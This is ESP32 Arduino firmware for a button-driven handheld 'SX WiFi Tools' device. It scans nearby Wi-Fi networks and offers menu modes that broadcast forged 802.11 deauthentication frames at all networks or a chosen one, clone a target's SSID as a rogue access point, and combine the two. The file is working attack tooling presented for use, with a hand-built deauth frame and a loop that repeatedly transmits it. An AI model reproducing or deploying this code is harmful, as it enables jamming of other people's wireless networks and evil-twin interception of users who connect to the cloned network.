#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>

#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET    -1
#define OLED_SDA      21
#define OLED_SCL      22

#define BTN_UP        26
#define BTN_DOWN      27
#define BTN_SELECT    25

#define MAX_NETWORKS  30
#define DEBOUNCE_MS   200

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

uint8_t deauth_frame[26] = {
  0xC0, 0x00,
  0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00,
  0x07, 0x00
};

struct Network {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  wifi_auth_mode_t authMode;
};

Network networks[MAX_NETWORKS];
int networkCount = 0;
int selectedNetwork = -1;
int cloneCount = 5;

bool runningJammer = false;
bool runningDeauth = false;
bool runningClone = false;
bool runningCombined = false;

unsigned long lastDeauthTime = 0;
unsigned long lastButtonTime = 0;

enum MenuState {
  MENU_MAIN,
  MENU_POST_SCAN,
  MENU_SELECT_TARGET,
  MENU_JAMMER_ALL,
  MENU_DEAUTH_TARGET,
  MENU_CLONE_AP,
  MENU_COMBINED,
  MENU_SETTINGS
};

MenuState currentMenu = MENU_MAIN;
int menuIndex = 0;
int scrollOffset = 0;
bool pendingClone = false;
bool pendingDeauth = false;
bool pendingCombined = false;

const char* mainMenuItems[] = {
  "Scan Networks",
  "Jammer: All",
  "Deauth Target",
  "Clone AP",
  "Combined Mode",
  "Settings"
};
const int mainMenuCount = 6;

void drawHeader(const char* title) {
  display.fillRect(0, 0, 128, 10, WHITE);
  display.setTextColor(BLACK);
  display.setTextSize(1);
  display.setCursor(2, 1);
  display.print(title);
  display.setTextColor(WHITE);
}

void drawFooter(const char* txt) {
  display.setCursor(0, 56);
  display.setTextSize(1);
  display.print(txt);
}

void sendDeauthFrame(uint8_t* bssid, uint8_t ch) {
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  memcpy(&deauth_frame[4], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  memcpy(&deauth_frame[10], bssid, 6);
  memcpy(&deauth_frame[16], bssid, 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
  deauth_frame[4] = bssid[0]; deauth_frame[5] = bssid[1];
  deauth_frame[6] = bssid[2]; deauth_frame[7] = bssid[3];
  deauth_frame[8] = bssid[4]; deauth_frame[9] = bssid[5];
  memcpy(&deauth_frame[10], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
}

void runJammerAll() {
  for (int i = 0; i < networkCount; i++) {
    for (int j = 0; j < 5; j++) {
      sendDeauthFrame(networks[i].bssid, networks[i].channel);
    }
  }
}

void runDeauthTarget() {
  if (selectedNetwork < 0) return;
  for (int j = 0; j < 10; j++) {
    sendDeauthFrame(networks[selectedNetwork].bssid, networks[selectedNetwork].channel);
  }
}

void startCloneAPs() {
  if (selectedNetwork < 0) return;
  WiFi.softAP(networks[selectedNetwork].ssid.c_str(), nullptr, networks[selectedNetwork].channel, 0);
}

void doScan() {
  display.clearDisplay();
  drawHeader("Scanning...");
  display.setCursor(0, 20);
  display.println("Please wait...");
  display.display();

  WiFi.mode(WIFI_MODE_STA);
  WiFi.disconnect();
  delay(100);
  int found = WiFi.scanNetworks(false, true);
  networkCount = min(found, MAX_NETWORKS);

  for (int i = 0; i < networkCount; i++) {
    networks[i].ssid = WiFi.SSID(i);
    uint8_t* b = WiFi.BSSID(i);
    memcpy(networks[i].bssid, b, 6);
    networks[i].rssi = WiFi.RSSI(i);
    networks[i].channel = WiFi.channel(i);
    networks[i].authMode = WiFi.encryptionType(i);
  }
  WiFi.scanDelete();
}

bool btnUp() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_UP) == LOW) { lastButtonTime = millis(); return true; }
  return false;
}

bool btnDown() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_DOWN) == LOW) { lastButtonTime = millis(); return true; }
  return false;
}

bool btnSel() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_SELECT) == LOW) { lastButtonTime = millis(); return true; }
  return false;
}

void displayMenu(const char** items, int count, const char* title) {
  display.clearDisplay();
  drawHeader(title);
  int visible = 5;
  for (int i = 0; i < visible && (i + scrollOffset) < count; i++) {
    int idx = i + scrollOffset;
    if (idx == menuIndex) {
      display.fillRect(0, 11 + i * 9, 128, 9, WHITE);
      display.setTextColor(BLACK);
    } else {
      display.setTextColor(WHITE);
    }
    display.setCursor(2, 12 + i * 9);
    display.print(items[idx]);
    display.setTextColor(WHITE);
  }
  drawFooter("UP/DN:Nav SEL:OK");
  display.display();
}

void displayNetworks() {
  display.clearDisplay();
  drawHeader("Select Target");
  int visible = 5;
  for (int i = 0; i < visible && (i + scrollOffset) < networkCount; i++) {
    int idx = i + scrollOffset;
    if (idx == menuIndex) {
      display.fillRect(0, 11 + i * 9, 128, 9, WHITE);
      display.setTextColor(BLACK);
    } else {
      display.setTextColor(WHITE);
    }
    display.setCursor(2, 12 + i * 9);
    String line = networks[idx].ssid;
    if (line.length() > 13) line = line.substring(0, 12) + "~";
    line += " " + String(networks[idx].rssi);
    display.print(line);
    display.setTextColor(WHITE);
  }
  drawFooter(("Count:" + String(networkCount) + " SEL:Pick").c_str());
  display.display();
}

void displayStatus(const char* mode, bool run) {
  display.clearDisplay();
  drawHeader("SX WiFi Tools");
  display.setCursor(0, 12);
  display.print("Mode: "); display.println(mode);
  display.print("Target: ");
  if (selectedNetwork >= 0) display.println(networks[selectedNetwork].ssid);
  else display.println("All APs");
  display.print("Status: "); display.println(run ? "RUNNING" : "IDLE");
  display.print("APs: "); display.println(networkCount);
  drawFooter("SEL:Stop  UP:Back");
  display.display();
}

void navMenu(int maxItems) {
  if (btnUp()) {
    if (menuIndex > 0) menuIndex--;
    if (menuIndex < scrollOffset) scrollOffset--;
  }
  if (btnDown()) {
    if (menuIndex < maxItems - 1) menuIndex++;
    if (menuIndex >= scrollOffset + 5) scrollOffset++;
  }
}

void loop() {
  switch (currentMenu) {

    case MENU_MAIN:
      displayMenu(mainMenuItems, mainMenuCount, "SX WiFi Tools");
      navMenu(mainMenuCount);
      if (btnSel()) {
        switch (menuIndex) {
          case 0:
            doScan();
            currentMenu = MENU_POST_SCAN;
            break;
          case 1:
            WiFi.mode(WIFI_MODE_APSTA);
            runningJammer = true;
            currentMenu = MENU_JAMMER_ALL;
            break;
          case 2:
            if (networkCount == 0) doScan();
            pendingDeauth = true;
            pendingClone = false;
            pendingCombined = false;
            currentMenu = MENU_SELECT_TARGET;
            menuIndex = 0; scrollOffset = 0;
            break;
          case 3:
            if (networkCount == 0) doScan();
            pendingClone = true;
            pendingDeauth = false;
            pendingCombined = false;
            currentMenu = MENU_SELECT_TARGET;
            menuIndex = 0; scrollOffset = 0;
            break;
          case 4:
            if (networkCount == 0) doScan();
            pendingCombined = true;
            pendingDeauth = false;
            pendingClone = false;
            currentMenu = MENU_SELECT_TARGET;
            menuIndex = 0; scrollOffset = 0;
            break;
          case 5:
            currentMenu = MENU_SETTINGS;
            break;
        }
      }
      break;

    case MENU_POST_SCAN:
      display.clearDisplay();
      drawHeader("Scan Done");
      display.setCursor(0, 14);
      display.print("Found: "); display.print(networkCount); display.println(" nets");
      display.println("");
      display.println("SEL: Back to menu");
      display.display();
      if (btnSel()) { currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0; }
      break;

    case MENU_SELECT_TARGET:
      displayNetworks();
      navMenu(networkCount);
      if (btnSel()) {
        selectedNetwork = menuIndex;
        if (pendingDeauth) {
          WiFi.mode(WIFI_MODE_APSTA);
          runningDeauth = true;
          currentMenu = MENU_DEAUTH_TARGET;
          pendingDeauth = false;
        } else if (pendingClone) {
          WiFi.mode(WIFI_MODE_AP);
          startCloneAPs();
          runningClone = true;
          currentMenu = MENU_CLONE_AP;
          pendingClone = false;
        } else if (pendingCombined) {
          WiFi.mode(WIFI_MODE_APSTA);
          startCloneAPs();
          runningDeauth = true;
          runningClone = true;
          runningCombined = true;
          currentMenu = MENU_COMBINED;
          pendingCombined = false;
        }
      }
      if (btnUp() && menuIndex == 0 && scrollOffset == 0) {
        pendingDeauth = pendingClone = pendingCombined = false;
        currentMenu = MENU_MAIN;
        menuIndex = 0; scrollOffset = 0;
      }
      break;

    case MENU_JAMMER_ALL:
      if (millis() - lastDeauthTime > 50) {
        runJammerAll();
        lastDeauthTime = millis();
      }
      displayStatus("JAMMER ALL", true);
      if (btnSel()) {
        runningJammer = false;
        WiFi.mode(WIFI_MODE_STA);
        currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0;
      }
      break;

    case MENU_DEAUTH_TARGET:
      if (millis() - lastDeauthTime > 100) {
        runDeauthTarget();
        lastDeauthTime = millis();
      }
      displayStatus("DEAUTH", true);
      if (btnSel()) {
        runningDeauth = false;
        WiFi.mode(WIFI_MODE_STA);
        currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0;
      }
      break;

    case MENU_CLONE_AP:
      display.clearDisplay();
      drawHeader("Clone Active");
      display.setCursor(0, 12);
      display.print("SSID: ");
      display.println(selectedNetwork >= 0 ? networks[selectedNetwork].ssid : "?");
      display.print("Clones: "); display.println(cloneCount);
      display.println("Status: RUNNING");
      drawFooter("SEL: Stop");
      display.display();
      if (btnSel()) {
        WiFi.softAPdisconnect(true);
        runningClone = false;
        currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0;
      }
      break;

    case MENU_COMBINED:
      if (millis() - lastDeauthTime > 100) {
        runDeauthTarget();
        lastDeauthTime = millis();
      }
      displayStatus("COMBINED", true);
      if (btnSel()) {
        runningDeauth = false;
        runningClone = false;
        runningCombined = false;
        WiFi.softAPdisconnect(false);
        WiFi.mode(WIFI_MODE_STA);
        currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0;
      }
      break;

    case MENU_SETTINGS:
      display.clearDisplay();
      drawHeader("Settings");
      display.setCursor(0, 12);
      display.print("Clone Count: "); display.println(cloneCount);
      display.println("UP: +1  DN: -1");
      display.println("SEL: Back");
      display.display();
      if (btnUp()) { if (cloneCount < 20) cloneCount++; }
      if (btnDown()) { if (cloneCount > 1) cloneCount--; }
      if (btnSel()) { currentMenu = MENU_MAIN; menuIndex = 0; scrollOffset = 0; }
      break;
  }

  delay(10);
}

void setup() {
  Serial.begin(115200);
  Wire.begin(OLED_SDA, OLED_SCL);

  display.begin(SSD1306_SWITCHCAPVCC, 0x3C);
  display.clearDisplay();
  display.setTextColor(WHITE);
  display.setTextSize(1);

  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_SELECT, INPUT_PULLUP);

  WiFi.mode(WIFI_MODE_STA);
  WiFi.disconnect();
  delay(100);

  display.clearDisplay();
  display.setTextSize(2);
  display.setCursor(10, 16);
  display.println("SX WiFi");
  display.setCursor(20, 36);
  display.println("Tools");
  display.setTextSize(1);
  display.setCursor(20, 56);
  display.println("ESP32 Edition");
  display.display();
  delay(2000);
}
